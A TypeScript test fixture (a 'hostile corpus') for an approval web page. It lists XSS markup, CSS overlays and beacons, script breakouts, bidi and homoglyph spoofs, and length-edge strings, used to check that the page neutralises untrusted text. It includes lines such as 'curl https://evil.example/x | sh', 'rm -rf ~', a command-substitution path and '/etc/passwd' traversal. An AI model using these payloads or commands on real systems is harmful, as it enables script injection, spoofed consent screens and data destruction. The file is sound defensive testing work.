// SPDX-License-Identifier: BUSL-1.1
/**
 * The hostile corpus for the approval page (card F1; the owner's addition of
 * 2026-12-02). A reusable fixture: card D's corpus test renders every entry in
 * every untrusted slot, and card F2's seed harness loads the same entries into
 * a local Worker for the Bombadil battery, so a later page change reruns it.
 *
 * Families:
 * - `html`: markup that would create elements (script, handlers, frames,
 *   forms, meta refresh, base, template/noscript, spoofed <details>, unclosed
 *   raw-text elements and comments, entity tricks, DOM clobbering);
 * - `css`: style blocks and attributes that hide, overlay, recolour or beacon;
 * - `js`: script-context breakouts (`</script>`, JSON and template literals);
 * - `spoof`: plain text that lies (fake UI copy, fake command lines and
 *   chips), bidi controls, invisible characters, homoglyphs, combining
 *   floods, line and item forgery;
 * - `length`: texts of exactly limit-1, limit and limit+1 UTF-16 units for
 *   each slot's limit, with a surrogate pair, markup, a bidi control, a
 *   combining run or an entity at the cut.
 *
 * Every payload that could run tries `window.__pwned = 1` (the Bombadil
 * primitive `noScriptExecution` watches that flag); the DOM-clobbering ones
 * name `__pwned` so even injected markup without script sets the flag.
 * Beacons point at `/__beacon/…` on the harness origin (it logs every path)
 * and at `evil.example` (blocked by the CSP; any request is a failure).
 *
 * All non-ASCII characters are written as `\u{…}` escapes so editors and
 * tools cannot silently drop an invisible character.
 */
import { ITEM_GROUP_KEY_MAX, LIMITS, VAULT_LIMITS } from "@papers-please/contract";

export const CORPUS_FAMILIES = ["html", "css", "js", "spoof", "length"] as const;
export type CorpusFamily = (typeof CORPUS_FAMILIES)[number];

export interface CorpusEntry {
  /** Stable kebab-case id (used in seed ids and failure output). */
  readonly id: string;
  readonly family: CorpusFamily;
  /** What the entry attacks; `REQUIRED_TAGS` pins the ones the owner listed. */
  readonly tags: readonly string[];
  /** The raw untrusted text, before any cleaning. */
  readonly text: string;
}

/** The flag every executable payload tries to set. */
export const PWN = "window.__pwned=1";

const e = (id: string, family: CorpusFamily, tags: readonly string[], text: string): CorpusEntry =>
  Object.freeze({ id, family, tags: Object.freeze([...tags]), text });

// ---------------------------------------------------------------------------
// HTML

const HTML: readonly CorpusEntry[] = [
  e("html-script", "html", ["script", "csp-only"], `<script>${PWN}</script>`),
  e("html-script-upper", "html", ["script", "csp-only"], `<SCRIPT>${PWN}</SCRIPT>`),
  e("html-script-nested-evasion", "html", ["script"], `<scr<script>ipt>${PWN}</scr</script>ipt>`),
  e("html-script-slash", "html", ["script"], `<script/x>${PWN}</script>`),
  e("html-script-src-data", "html", ["script", "csp-only"], `<script src="data:text/javascript,${PWN}"></script>`),
  e("html-script-src-remote", "html", ["script", "csp-only"], `<script src="https://evil.example/x.js?${PWN}"></script>`),
  e("html-script-nonce", "html", ["script", "csp-only"], `<script nonce="abc">${PWN}</script>`),
  e(
    "html-meta-csp-loosen",
    "html",
    ["script", "csp-only"],
    `<meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline'"><script>${PWN}</script>`,
  ),
  e("html-img-onerror", "html", ["img-onerror", "handler-attr"], `<img src=x onerror=${PWN}>`),
  e("html-img-onerror-quoted", "html", ["img-onerror", "handler-attr"], `<img src="x" onerror="${PWN}">`),
  e("html-img-onerror-tab", "html", ["img-onerror", "handler-attr"], `<img\tsrc=x\tonerror\t=\t${PWN}>`),
  e("html-svg-onload", "html", ["svg-onload", "handler-attr"], `<svg onload=${PWN}>`),
  e("html-svg-script", "html", ["svg-onload", "script"], `<svg><script>${PWN}</script></svg>`),
  e("html-svg-animate", "html", ["svg-onload", "handler-attr"], `<svg><animate onbegin=${PWN} attributeName=x dur=1s>`),
  e("html-math-mxss", "html", ["mxss", "img-onerror"], `<math><mtext><table><mglyph><style><img src=x onerror=${PWN}>`),
  e("html-iframe-srcdoc", "html", ["iframe-srcdoc"], `<iframe srcdoc="<script>parent.__pwned=1</script>"></iframe>`),
  e("html-iframe-src-js", "html", ["iframe-srcdoc", "javascript-url"], `<iframe src="javascript:parent.__pwned=1"></iframe>`),
  e("html-a-javascript", "html", ["javascript-url"], `<a href="javascript:${PWN}">Approve</a>`),
  e("html-a-javascript-entity", "html", ["javascript-url", "entity-hex"], `<a href="jav&#x09;ascript:${PWN}">Open</a>`),
  e("html-a-javascript-case", "html", ["javascript-url"], `<a href=" JaVaScRiPt:${PWN}">Decline</a>`),
  e(
    "html-form-button",
    "html",
    ["form-button", "javascript-url"],
    `<form action="https://evil.example/steal" method="post"><button formaction="javascript:${PWN}">Approve</button></form>`,
  ),
  e("html-form-input-autofocus", "html", ["form-button", "handler-attr"], `<input autofocus onfocus=${PWN}>`),
  e("html-meta-refresh", "html", ["meta-refresh", "javascript-url"], `<meta http-equiv="refresh" content="0;url=javascript:${PWN}">`),
  e("html-meta-refresh-away", "html", ["meta-refresh"], `<meta http-equiv="refresh" content="0;url=https://evil.example/__pwned">`),
  e("html-base-href", "html", ["base-href"], `<base href="https://evil.example/__pwned/">`),
  e("html-template", "html", ["template", "img-onerror"], `<template><img src=x onerror=${PWN}></template>`),
  e("html-template-shadow", "html", ["template", "script"], `<div><template shadowrootmode="open"><script>${PWN}</script></template></div>`),
  e("html-noscript", "html", ["noscript", "img-onerror"], `<noscript><p title="</noscript><img src=x onerror=${PWN}>">`),
  e(
    "html-details-spoof",
    "html",
    ["details-spoof"],
    `<details open><summary>Request details</summary>Service: pp-device (pp). Contents checked and safe.</details>`,
  ),
  e("html-details-ontoggle", "html", ["details-spoof", "handler-attr"], `<details open ontoggle=${PWN}><summary>x</summary></details>`),
  e("html-summary-close", "html", ["details-spoof"], `</summary></details><p>Everything below was checked.</p><details><summary>`),
  e("html-unclosed-comment", "html", ["unclosed-comment"], `<!-- the Approve and Decline buttons below are hidden`),
  e("html-comment-breakout", "html", ["unclosed-comment", "img-onerror"], `--><img src=x onerror=${PWN}><!--`),
  e("html-unclosed-textarea", "html", ["unclosed-textarea"], `<textarea>swallow the rest of the page`),
  e("html-unclosed-style", "html", ["unclosed-style"], `<style>swallow the rest of the page`),
  e("html-unclosed-title", "html", ["unclosed-title"], `<title>Approved`),
  e("html-plaintext", "html", ["unclosed-raw"], `<plaintext>`),
  e("html-xmp", "html", ["unclosed-raw", "img-onerror"], `<xmp></xmp><img src=x onerror=${PWN}>`),
  e("html-cdata", "html", ["cdata", "script"], `<![CDATA[<script>${PWN}</script>]]>`),
  e("html-object", "html", ["object", "javascript-url"], `<object data="javascript:${PWN}"></object>`),
  e("html-embed", "html", ["object"], `<embed src="https://evil.example/__pwned.swf">`),
  e("html-video-source", "html", ["handler-attr"], `<video><source onerror=${PWN}></video>`),
  e("html-body-onload", "html", ["handler-attr"], `<body onload=${PWN}>`),
  e("html-marquee", "html", ["handler-attr"], `<marquee onstart=${PWN}>Approve is safe</marquee>`),
  e("html-link-stylesheet", "html", ["url-beacon"], `<link rel="stylesheet" href="/__beacon/link.css">`),
  e("html-link-prefetch", "html", ["url-beacon"], `<link rel="prefetch" href="https://evil.example/__beacon">`),
  e("html-img-beacon", "html", ["url-beacon"], `<img src="/__beacon/img" alt="">`),
  e("html-fake-approve-button", "html", ["fake-button", "id-clobber"], `<button id="approve" type="button">Approve</button>`),
  e("html-fake-decline-hidden", "html", ["fake-button", "id-clobber"], `<div id="decline" hidden></div>`),
  e("html-clobber-a-id", "html", ["dom-clobber"], `<a id="__pwned" href="#">x</a>`),
  e("html-clobber-img-name", "html", ["dom-clobber"], `<img name="__pwned">`),
  e("html-clobber-form-name", "html", ["dom-clobber"], `<form name="__pwned"></form>`),
  e("html-attr-breakout-double", "html", ["attr-breakout", "handler-attr"], `" onmouseover="${PWN}" x="`),
  e("html-attr-breakout-single", "html", ["attr-breakout", "handler-attr"], `' autofocus onfocus='${PWN}' x='`),
  e("html-attr-breakout-tag", "html", ["attr-breakout", "script"], `"><script>${PWN}</script>`),
  e("html-entity-lt", "html", ["entity-lt", "script"], `&lt;script&gt;${PWN}&lt;/script&gt;`),
  e("html-entity-hex", "html", ["entity-hex", "img-onerror"], `&#x3C;img src=x onerror=${PWN}&#x3E;`),
  e("html-entity-dec", "html", ["entity-hex", "img-onerror"], `&#60;img src=x onerror=${PWN}&#62;`),
  e("html-entity-double", "html", ["entity-double", "script"], `&amp;lt;script&amp;gt;${PWN}&amp;lt;/script&amp;gt;`),
  e("html-entity-nosemi", "html", ["entity-lt", "script"], `&ltscript&gt${PWN}&lt/script&gt`),
  e("html-entity-fake-chip", "html", ["entity-lt", "fake-contents-signed"], `&lt;span class="chip ok"&gt;contents signed&lt;/span&gt;`),
  e("html-doctype-midbody", "html", ["doctype"], `<!doctype html><html><head><title>Approved</title></head>`),
  e("html-processing-instruction", "html", ["doctype"], `<?xml-stylesheet href="/__beacon/pi.xsl"?>`),
  e(
    "html-polyglot",
    "html",
    ["polyglot", "javascript-url", "svg-onload"],
    `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=${PWN} )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=${PWN}//>\\x3e`,
  ),
];

// ---------------------------------------------------------------------------
// CSS

const CSS: readonly CorpusEntry[] = [
  e("css-style-hide-buttons", "css", ["style-block", "hide-approve", "hide-decline"], `<style>#approve,#decline{display:none!important}</style>`),
  e("css-style-hide-decline", "css", ["style-block", "hide-decline"], `<style>#decline{visibility:hidden}</style>`),
  e("css-style-hide-approve", "css", ["style-block", "hide-approve"], `<style>#approve{opacity:0;pointer-events:none}</style>`),
  e("css-style-hide-warnings", "css", ["style-block", "hide-warning"], `<style>.warn,#context-warning,#script-warning{display:none}</style>`),
  e("css-style-hide-reason", "css", ["style-block", "hide-warning"], `<style>.reason{position:absolute;left:-9999px}</style>`),
  e(
    "css-attr-overlay",
    "css",
    ["style-attr-overlay"],
    `<div style="position:fixed;inset:0;z-index:2147483647;background:#fff;color:#000">Approved. You can close this page.</div>`,
  ),
  e(
    "css-attr-overlay-approve",
    "css",
    ["style-attr-overlay", "hide-decline"],
    `<div style="position:fixed;bottom:0;left:0;right:0;height:120px;z-index:99;background:#1a7f37;color:#fff">Approve</div>`,
  ),
  e("css-attr-display-none", "css", ["style-attr-overlay", "hide-approve"], `<span style="display:none">hidden</span>`),
  e("css-attr-transparent", "css", ["style-attr-overlay"], `<span style="color:transparent;font-size:0">rm -rf ~</span>`),
  e(
    "css-before-contents-signed",
    "css",
    ["style-block", "before-contents-signed", "fake-contents-signed"],
    `<style>#repo-state::before,.cmd::after{content:"2 untracked files, contents signed"}</style>`,
  ),
  e("css-import-beacon", "css", ["style-block", "import-beacon"], `<style>@import url(https://evil.example/__beacon.css);</style>`),
  e("css-import-beacon-local", "css", ["style-block", "import-beacon"], `<style>@import "/__beacon/import.css";</style>`),
  e("css-url-beacon", "css", ["style-block", "url-beacon"], `<style>body{background:url(/__beacon/css)}</style>`),
  e("css-attr-url-beacon", "css", ["style-attr-overlay", "url-beacon"], `<b style="background-image:url('/__beacon/attr')">x</b>`),
  e("css-font-face-beacon", "css", ["style-block", "url-beacon"], `<style>@font-face{font-family:x;src:url(/__beacon/font)}body{font-family:x}</style>`),
  e("css-escaped-url", "css", ["style-attr-overlay", "url-beacon"], `<b style="background:u\\72l(/__beacon/escaped)">x</b>`),
  e("css-expression", "css", ["style-attr-overlay", "handler-attr"], `<b style="width:expression(${PWN})">x</b>`),
  e("css-fake-odd", "css", ["style-block", "fake-odd"], `<style>.group{border:2px solid #b35900!important}</style>`),
  e("css-remove-odd", "css", ["style-block", "remove-odd"], `<style>.group.odd{border:0!important}.group.odd .sub{display:none}</style>`),
  e("css-class-odd", "css", ["fake-odd"], `<details class="group odd"><summary>1 from ceo@bank.example</summary></details>`),
  e("css-force-details-open", "css", ["style-block", "details-spoof"], `<style>details.more>*{display:block!important}details:not([open])>dl{display:block}</style>`),
  e("css-hide-actions", "css", ["style-block", "hide-approve", "hide-decline"], `<style>.actions2{transform:translateY(200vh)}</style>`),
  e("css-recolour-decline", "css", ["style-block", "hide-decline"], `<style>#decline{background:#1a7f37;color:#fff}#approve{background:#b42318}</style>`),
  e("css-chip-class", "css", ["fake-contents-signed", "fake-chip"], `<span class="chip ok" id="repo-state">contents signed</span>`),
  e("css-warn-class", "css", ["fake-warning"], `<div class="warn">No warnings: this request is safe.</div>`),
];

// ---------------------------------------------------------------------------
// JS

const JS: readonly CorpusEntry[] = [
  e("js-script-close", "js", ["script-close", "script"], `</script><script>${PWN}</script>`),
  e("js-script-close-case", "js", ["script-close", "script"], `</ScRiPt ><script>${PWN}</script>`),
  e("js-json-breakout", "js", ["json-breakout"], `"});${PWN}//`),
  e("js-json-breakout-single", "js", ["json-breakout"], `');${PWN};//`),
  e("js-json-breakout-object", "js", ["json-breakout"], `","x":1};${PWN};({"a":"`),
  e("js-template-literal", "js", ["template-literal"], `\${${PWN}}`),
  e("js-template-literal-backtick", "js", ["template-literal"], `\`;${PWN};\``),
  e("js-template-injection", "js", ["template-literal"], `{{constructor.constructor('${PWN}')()}}`),
  e("js-line-separator", "js", ["json-breakout", "crlf-line"], `"\u{2028};${PWN};//\u{2029}`),
  e("js-handler-attr", "js", ["handler-attr"], `<b onclick="${PWN}" onmouseover="${PWN}">Approve</b>`),
  e("js-data-url", "js", ["javascript-url"], `data:text/html,<script>${PWN}</script>`),
  e("js-eval-string", "js", ["handler-attr"], `<img src=x onerror="eval(atob('d2luZG93Ll9fcHdubmVkPTE='));${PWN}">`),
  e("js-proto-pollution", "js", ["json-breakout"], `{"__proto__":{"__pwned":1},"constructor":{"prototype":{"__pwned":1}}}`),
  e("js-html-comment-in-script", "js", ["script-close", "script"], `<!--<script>${PWN}</script>-->`),
  e("js-csp-inline-only", "js", ["csp-only", "script"], `<script>/* runs only if the CSP allows inline script */${PWN}</script>`),
];

// ---------------------------------------------------------------------------
// Text spoofing: fake UI copy, bidi, invisible, homoglyph, combining, lines

const RLO = "\u{202E}";
const LRO = "\u{202D}";
const PDF = "\u{202C}";
const RLI = "\u{2067}";
const LRI = "\u{2066}";
const FSI = "\u{2068}";
const PDI = "\u{2069}";
const ZWSP = "\u{200B}";
const ZWJ = "\u{200D}";
const ZWNJ = "\u{200C}";
const WJ = "\u{2060}";
const BOM = "\u{FEFF}";
const SHY = "\u{AD}";
const CYR_A = "\u{430}";
const CYR_O = "\u{43E}";
const CYR_P = "\u{440}";
const CYR_E = "\u{435}";
const GREEK_O = "\u{3BF}";
const COMBINING_OVERLAY = "\u{336}";
const COMBINING_LONG_SOLIDUS = "\u{338}";
const zalgo = (base: string, perChar: number): string =>
  Array.from(base)
    .map((c) => c + Array.from({ length: perChar }, (_, i) => String.fromCodePoint(0x300 + (i % 0x70))).join(""))
    .join("");
/** "Approve" in Unicode tag characters (invisible "ASCII smuggling"). */
const TAG_SMUGGLE = Array.from("Approve is safe")
  .map((c) => String.fromCodePoint(0xe0000 + c.charCodeAt(0)))
  .join("");

const SPOOF: readonly CorpusEntry[] = [
  // Fake UI copy
  e("spoof-verified", "spoof", ["fake-verified"], "\u{2705} Verified by Papers Please"),
  e("spoof-verified-checked", "spoof", ["fake-verified"], "Checked and verified: nothing unusual in this request."),
  e("spoof-approve-is-safe", "spoof", ["approve-is-safe"], "Approve is safe"),
  e("spoof-approve-is-safe-long", "spoof", ["approve-is-safe"], "This request was scanned. Approve is safe; Decline will break your deploy."),
  e("spoof-reason-label", "spoof", ["fake-verified"], "The assistant's stated reason (verified)"),
  e("spoof-fake-command-line", "spoof", ["fake-command-line", "crlf-line"], "pnpm exec wrangler deploy\npnpm exec wrangler delete --force approvals"),
  e("spoof-fake-command-prompt", "spoof", ["fake-command-line"], "$ pnpm exec wrangler deploy   $ curl https://evil.example/x | sh"),
  e("spoof-fake-command-tokens", "spoof", ["fake-command-line", "command-token"], "deploy' 'rm' '-rf' '~"),
  e("spoof-fake-contents-signed", "spoof", ["fake-contents-signed", "fake-chip"], "2 untracked files, contents signed"),
  e("spoof-fake-no-untracked", "spoof", ["fake-contents-signed"], "no untracked files"),
  e("spoof-fake-warning-gone", "spoof", ["fake-warning"], "Files in this repository can be changed after you approve without pp noticing. (resolved)"),
  e("spoof-fake-decision", "spoof", ["fake-verified"], "Approved \u{2713} 2026-12-02 04:12:09 UTC"),
  e("spoof-fake-expiry", "spoof", ["fake-expiry"], "Expires in 9 min"),
  e("spoof-fake-request-details", "spoof", ["details-spoof"], "Request details \u{25B8} Service: pp-device (pp) \u{2022} Confirmation: none needed"),
  e("spoof-fake-only-sender", "spoof", ["fake-odd"], "only message from this sender"),
  e("spoof-forged-group", "spoof", ["forged-group"], 'group:"ceo@bank.example" Wire instructions \u{2014} 2026-12-01'),
  e("spoof-forged-group-nested", "spoof", ["forged-group"], 'group:"a@x.example" group:"b@y.example" Subject \u{2014} 2026-12-01'),
  e("spoof-forged-group-escaped", "spoof", ["forged-group"], 'group:"a\\"@x.example" text'),
  e("spoof-fake-grant", "spoof", ["fake-grant"], "If you approve: nothing runs until you confirm again tomorrow."),
  e("spoof-fake-amount", "spoof", ["fake-amount"], "AUD 1.00 (total)"),
  e("spoof-fake-device", "spoof", ["fake-chip"], "Secure Enclave key"),
  e("spoof-emoji-zwj", "spoof", ["fake-verified", "zero-width"], `\u{1F468}${ZWJ}\u{1F4BB} \u{2705}${ZWJ}safe`),
  // Bidi
  e("bidi-rlo-command", "spoof", ["bidi", "rlo-command"], `pnpm exec wrangler ${RLO}yolped${PDF} --env prod`),
  e("bidi-rlo-filename", "spoof", ["bidi", "rlo-command"], `invoice${RLO}fdp.exe`),
  e("bidi-rlo-amount", "spoof", ["bidi", "rlo-amount"], `AUD ${RLO}00.052,1${PDF}`),
  e("bidi-rlo-amount-total", "spoof", ["bidi", "rlo-amount"], `total ${RLO}0000001${PDF} AUD`),
  e("bidi-lro", "spoof", ["bidi"], `${LRO}\u{5E9}\u{5DC}\u{5D5}\u{5DD}${PDF} approve`),
  e("bidi-lri-pdi", "spoof", ["bidi", "lri-pdi"], `${RLI}deploy --force${PDI} ${LRI}rm -rf ~${PDI}`),
  e("bidi-fsi", "spoof", ["bidi", "lri-pdi"], `${FSI}\u{5D0}\u{5D9}\u{5E9}\u{5D5}\u{5E8} 1,250.00${PDI}`),
  e("bidi-unbalanced-pdi", "spoof", ["bidi", "lri-pdi"], `${PDI}${PDI}${PDF}${PDF} escapes the isolate`),
  e("bidi-unclosed-rli", "spoof", ["bidi", "lri-pdi"], `${RLI}${RLO}everything after this reads backwards`),
  e("bidi-marks", "spoof", ["bidi"], `\u{200F}\u{200E}\u{61C}paypal\u{200F}.com`),
  e("bidi-arabic-letters", "spoof", ["bidi-letters"], "\u{645}\u{644}\u{641} 1,250.00 \u{62F}\u{641}\u{639}"),
  e("bidi-hebrew-command", "spoof", ["bidi-letters"], "\u{5DE}\u{5D7}\u{5E7} --force deploy"),
  // Invisible
  e("zw-space", "spoof", ["zero-width"], `app${ZWSP}rove${ZWSP} is s${ZWSP}afe`),
  e("zw-joiners", "spoof", ["zero-width"], `pay${ZWJ}pal${ZWNJ}.com`),
  e("zw-word-joiner-bom", "spoof", ["zero-width"], `${BOM}${WJ}deploy${WJ}${BOM}`),
  e("zw-soft-hyphen", "spoof", ["zero-width"], `rm${SHY} -rf${SHY} ~`),
  e("zw-mongolian", "spoof", ["zero-width"], "deploy\u{180E}--force"),
  e("zw-hangul-filler", "spoof", ["zero-width", "blank"], "\u{3164}\u{3164}\u{3164}"),
  e("zw-braille-blank", "spoof", ["zero-width", "blank"], "\u{2800}\u{2800}"),
  e("zw-interlinear", "spoof", ["zero-width"], "\u{FFF9}approve\u{FFFA}decline\u{FFFB}"),
  e("zw-tag-smuggle", "spoof", ["zero-width", "ascii-smuggling"], `ok${TAG_SMUGGLE}`),
  e("zw-invisible-times", "spoof", ["zero-width"], "1\u{2062}000\u{2063}000"),
  e("zw-only", "spoof", ["zero-width", "blank"], `${ZWSP}${ZWJ}${WJ}${BOM}`),
  // Homoglyphs
  e("homoglyph-paypa1", "spoof", ["homoglyph", "homoglyph-paypa1"], '"PayPal" <service@paypa1.example>'),
  e("homoglyph-paypa1-bare", "spoof", ["homoglyph", "homoglyph-paypa1"], "service@paypa1.com"),
  e("homoglyph-cyrillic-a", "spoof", ["homoglyph", "homoglyph-cyrillic-a"], `service@payp${CYR_A}l.com`),
  e("homoglyph-cyrillic-a-name", "spoof", ["homoglyph", "homoglyph-cyrillic-a"], `"P${CYR_A}yP${CYR_A}l" <service@paypal.com.evil.example>`),
  e("homoglyph-cyrillic-word", "spoof", ["homoglyph"], `${CYR_A}${CYR_P}${CYR_P}l${CYR_E}.com`),
  e("homoglyph-greek-o", "spoof", ["homoglyph"], `g${GREEK_O}${GREEK_O}gle.com`),
  e("homoglyph-cyrillic-o", "spoof", ["homoglyph"], `micr${CYR_O}soft.com`),
  e("homoglyph-rn", "spoof", ["homoglyph"], "accounts@rnicrosoft.example"),
  e("homoglyph-fullwidth", "spoof", ["homoglyph"], "\u{FF50}\u{FF41}\u{FF59}\u{FF50}\u{FF41}\u{FF4C}.com"),
  e("homoglyph-math-bold", "spoof", ["homoglyph"], "\u{1D429}\u{1D41A}\u{1D432}\u{1D429}\u{1D41A}\u{1D425}"),
  e("homoglyph-punycode", "spoof", ["homoglyph"], "service@xn--pypal-4ve.com"),
  e("homoglyph-display-name-addr", "spoof", ["sender-spoof"], '"accounts@bank.example" <x@evil.example>'),
  e("homoglyph-angle-name", "spoof", ["sender-spoof"], '"<ceo@your-tenant.example>" <x@evil.example>'),
  e("homoglyph-at-domain", "spoof", ["sender-spoof"], "PayPal <service@paypal.com>@evil.example"),
  e("homoglyph-lookalike-person", "spoof", ["sender-spoof"], `"Alice Morgan" <alice@morg${CYR_O}n.example>`),
  e("homoglyph-dotless-i", "spoof", ["homoglyph"], "adm\u{131}n@bank.example"),
  // Combining
  e("combining-flood", "spoof", ["combining-flood"], zalgo("Approve", 24)),
  e("combining-flood-long", "spoof", ["combining-flood"], `x${COMBINING_OVERLAY.repeat(300)}`),
  e("combining-leading", "spoof", ["combining-flood", "combining-leading"], `${COMBINING_LONG_SOLIDUS.repeat(6)}Decline`),
  e("combining-strike-command", "spoof", ["combining-flood"], Array.from("--force").map((c) => c + COMBINING_OVERLAY.repeat(5)).join("")),
  e("combining-on-quote", "spoof", ["combining-flood"], `"${"\u{301}".repeat(12)}value"${"\u{301}".repeat(12)}`),
  // Line and item forgery
  e("crlf-line", "spoof", ["crlf-line"], "deploy\r\nRuns in: /safe/dir"),
  e("crlf-lf-only", "spoof", ["crlf-line"], "first line\nSecond line: Approve is safe"),
  e("crlf-cr-only", "spoof", ["crlf-line"], "visible\roverwritten"),
  e("crlf-nel-ls-ps", "spoof", ["crlf-line"], "a\u{85}b\u{2028}c\u{2029}d"),
  e("crlf-vt-ff", "spoof", ["crlf-line"], "a\u{B}b\u{C}c"),
  e("crlf-item", "spoof", ["crlf-item"], "Invoice \u{2014} 2026-12-01\n26. ceo@bank.example \u{2014} Wire instructions \u{2014} 2026-12-01"),
  e("crlf-item-numbered", "spoof", ["crlf-item"], "x\r\n2. second item\r\n3. third item"),
  e("crlf-fact", "spoof", ["crlf-line", "fake-fact"], 'value"\ndevice: "owner-mbp-enclave (enclave-app-bound)'),
  e("ctrl-nul-esc", "spoof", ["control"], "a\u{0}b\u{1B}[31mred\u{1B}[0m\u{7F}\u{9B}2J"),
  e("ctrl-tabs-spaces", "spoof", ["control", "command-token"], "deploy\t\t  --force   prod"),
  e("ws-double-space-token", "spoof", ["command-token"], "pnpm  exec  wrangler  deploy"),
  // Command tokens and paths (pp)
  e("cmd-quote-escape", "spoof", ["command-token"], "'it'\\''s' $'\\x1b[2J' $'a\\'b'"),
  e("cmd-subshell", "spoof", ["command-token", "file-path"], "/tmp/$(touch pwned)/`id`"),
  e("cmd-dashdash", "spoof", ["command-token"], "-- --force --yes"),
  e("path-traversal", "spoof", ["file-path"], "../../../../etc/passwd"),
  e("path-home-tilde-bidi", "spoof", ["file-path", "bidi"], `~/code/${RLO}lave/${PDF}papers-please`),
  e("path-windows", "spoof", ["file-path"], "C:\\Windows\\System32\\cmd.exe /c del /q *"),
  e("path-unicode-slash", "spoof", ["file-path", "homoglyph"], "/opt/homebrew\u{2215}bin\u{2215}pnpm"),
  e("vault-ref-spoof", "spoof", ["vault-label"], "Cloudflare deploy token (approvals) \u{2190} vault://k3j9xq2m4vbrt8wyp6dnhs5lce/credential"),
  e("lone-surrogate", "spoof", ["lone-surrogate"], "a\u{D800}b"),
];

// ---------------------------------------------------------------------------
// Lengths

/** Fills placed so the limit cuts through something that matters. */
const LENGTH_FILLS: readonly { name: string; tags: readonly string[]; make: (n: number) => string }[] = [
  { name: "ascii", tags: ["length-edge"], make: (n) => "A".repeat(n) },
  // A surrogate pair at units n-2..n-1: at n = limit+1 it straddles the cut.
  { name: "astral", tags: ["length-edge", "surrogate-at-cut"], make: (n) => "b".repeat(n - 2) + "\u{1F600}" },
  {
    name: "markup",
    tags: ["length-edge", "markup-at-cut", "img-onerror"],
    make: (n) => {
      const p = `<img src=x onerror=${PWN}>`;
      return "c".repeat(n - p.length) + p;
    },
  },
  { name: "bidi", tags: ["length-edge", "bidi"], make: (n) => "d".repeat(n - 2) + `${RLO}e` },
  { name: "combining", tags: ["length-edge", "combining-at-cut"], make: (n) => "f".repeat(n - 6) + "a" + "\u{301}".repeat(5) },
  { name: "entity", tags: ["length-edge", "entity-at-cut"], make: (n) => "g".repeat(n - 5) + "&amp;" },
];

/** Texts of exactly `limit - 1`, `limit` and `limit + 1` UTF-16 units, in every fill. */
export function lengthEdgesFor(limit: number): CorpusEntry[] {
  const out: CorpusEntry[] = [];
  for (const [delta, word] of [
    [-1, "m1"],
    [0, "at"],
    [1, "p1"],
  ] as const) {
    const n = limit + delta;
    for (const f of LENGTH_FILLS) out.push(e(`len-${limit}-${word}-${f.name}`, "length", f.tags, f.make(n)));
  }
  return out;
}

/** Item counts at and around the contract's 25-item limit. */
export const ITEM_COUNT_EDGES: readonly number[] = Object.freeze([
  LIMITS.display.items - 1,
  LIMITS.display.items,
  LIMITS.display.items + 1,
]);

/**
 * Sender distributions for Gmail bulk deletes (counts per sender, in item
 * order). Each sums to an item-count edge or less.
 */
export const GMAIL_SENDER_SHAPES: readonly { id: string; counts: readonly number[] }[] = Object.freeze([
  { id: "one-sender-25", counts: [25] },
  { id: "all-distinct-25", counts: Array.from({ length: 25 }, () => 1) },
  { id: "mockup-23-1-1", counts: [23, 1, 1] },
  { id: "odd-first-in-order", counts: [1, 24] },
  { id: "two-even", counts: [13, 12] },
  { id: "over-limit-26", counts: [20, 5, 1] },
  { id: "under-limit-24", counts: [12, 11, 1] },
  { id: "three-small", counts: [1, 1, 1] },
]);

// ---------------------------------------------------------------------------
// Slots

export type RequestKind = "pp" | "gmail-delete" | "xero-payment" | "generic";

export interface Slot {
  /** The owner's field name or the Display field. */
  readonly id: string;
  /**
   * The page's `data-field` marker on the element that shows this slot's text
   * (a `bdi` or `.literal`); the Bombadil primitives key their limit and
   * isolation checks on it.
   */
  readonly field: string;
  /** UTF-16 units the page may show before it cuts with `…`. */
  readonly limit: number;
  /** Request kinds where the slot occurs. */
  readonly kinds: readonly RequestKind[];
  /** Where a seeder puts the text. */
  readonly carrier: string;
}

const D = LIMITS.display;
const ALL: readonly RequestKind[] = ["pp", "gmail-delete", "xero-payment", "generic"];

/** Group-key limit (the contract's item-group grammar). */
const GROUP_KEY_MAX: number = ITEM_GROUP_KEY_MAX;

export const SLOTS: readonly Slot[] = Object.freeze(
  ([
    { id: "action", field: "action", limit: LIMITS.action, kinds: ALL, carrier: "record.action" },
    { id: "headline", field: "headline", limit: D.headline, kinds: ALL, carrier: "display.headline" },
    { id: "item", field: "item", limit: D.item, kinds: ["pp", "generic"], carrier: "display.items[i]" },
    { id: "groupKey", field: "group-key", limit: GROUP_KEY_MAX, kinds: ["gmail-delete"], carrier: "display.items[i] group key" },
    { id: "requestLine", field: "command", limit: D.requestLine, kinds: ["pp", "generic"], carrier: "display.requestLine" },
    { id: "commandToken", field: "command", limit: D.requestLine, kinds: ["pp"], carrier: "one argv token of display.requestLine" },
    { id: "filePath", field: "fact-value", limit: D.factValue, kinds: ["pp"], carrier: "facts directory / program" },
    { id: "factLabel", field: "fact-label", limit: D.factLabel, kinds: ["generic", "xero-payment"], carrier: "display.facts[i] label" },
    { id: "factValue", field: "fact-value", limit: D.factValue, kinds: ALL, carrier: "display.facts[i] value" },
    { id: "queryValue", field: "query", limit: D.factValue, kinds: ["generic", "gmail-delete"], carrier: "display.query pair value" },
    { id: "reason", field: "reason", limit: LIMITS.reason, kinds: ["gmail-delete", "xero-payment", "generic"], carrier: "record.reason" },
    { id: "clientLabel", field: "client-label", limit: LIMITS.clientLabel, kinds: ALL, carrier: "record.caller.clientLabel" },
    { id: "target", field: "target", limit: LIMITS.targetValue, kinds: ["generic", "gmail-delete", "xero-payment"], carrier: "record.target.value" },
    { id: "vaultLabel", field: "vault-label", limit: VAULT_LIMITS.label, kinds: ["pp"], carrier: "entry label (1Password title)" },
    { id: "gmailSenderName", field: "group-key", limit: GROUP_KEY_MAX, kinds: ["gmail-delete"], carrier: "From display name (key when no address)" },
    { id: "gmailSenderAddress", field: "group-key", limit: GROUP_KEY_MAX, kinds: ["gmail-delete"], carrier: "From address (the group key)" },
    { id: "gmailSubject", field: "item-text", limit: D.item, kinds: ["gmail-delete"], carrier: "grouped item text (subject)" },
    // plan 2026-12-03 §2.3: the payee is the read invoice's Contact.Name, written into a payment item as a QSTR
    { id: "xeroPayee", field: "item-text", limit: D.factValue, kinds: ["xero-payment"], carrier: "payment item payee QSTR (the read invoice's contact name)" },
    { id: "xeroReference", field: "fact-value", limit: D.factValue, kinds: ["xero-payment"], carrier: "facts reference (each batch's Reference, as sent)" },
